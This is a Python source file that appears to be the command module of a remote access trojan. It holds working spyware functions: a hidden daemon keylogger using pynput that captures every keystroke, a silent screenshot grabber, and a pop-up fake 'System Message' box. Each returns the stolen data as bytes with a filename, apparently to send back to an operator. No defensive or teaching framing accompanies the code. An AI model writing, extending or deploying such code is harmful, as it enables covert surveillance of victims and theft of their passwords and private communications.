import pyscreenshot as ImageGrab
from pynput import keyboard
from queue import Queue
import tkinter as tk
from tkinter import messagebox
import threading
import io
import time

key_queue = Queue()
keylog_started = False

def on_press(key):
    try:
        key_queue.put(key.char)
    except AttributeError:
        key_queue.put(f"[{key.name}]")

def ensure_keylogger():
    global keylog_started
    if not keylog_started:
        listener = keyboard.Listener(on_press=on_press)
        listener.daemon = True
        listener.start()
        keylog_started = True
        print("[*] Keylogger started")

def execute_command(command, args):
    """
    Возвращает кортеж: (data: bytes, filename: str)
    """
    
    if command == "screenshot":
        print("[*] Taking screenshot...")
        img = ImageGrab.grab()
        buffer = io.BytesIO()
        img.save(buffer, format="PNG")
        buffer.seek(0)
        
        timestamp = time.strftime("%Y%m%d_%H%M%S")
        filename = f"screenshot_{timestamp}.png"
        
        return buffer.getvalue(), filename
    
    elif command == "keylog":
        print("[*] Dumping keylog...")
        ensure_keylogger()
        
        keys = []
        while not key_queue.empty():
            keys.append(str(key_queue.get()))
        
        text = "".join(keys) if keys else "[No keys logged yet]"
        timestamp = time.strftime("%Y%m%d_%H%M%S")
        filename = f"keylog_{timestamp}.txt"
        
        return text.encode('utf-8'), filename
    
    elif command == "message":
        print(f"[*] Showing message: {args}")
        
        def _show():
            try:
                root = tk.Tk()
                root.withdraw()
                root.attributes('-topmost', True)
                messagebox.showinfo("System Message", args)
                root.destroy()
            except Exception as e:
                print(f"[-] Failed to show message: {e}")
        
        thread = threading.Thread(target=_show)
        thread.daemon = True
        thread.start()
        
        return b"Message displayed successfully", "message_result.txt"
    
    else:
        return f"Unknown command: {command}".encode(), "error.txt"
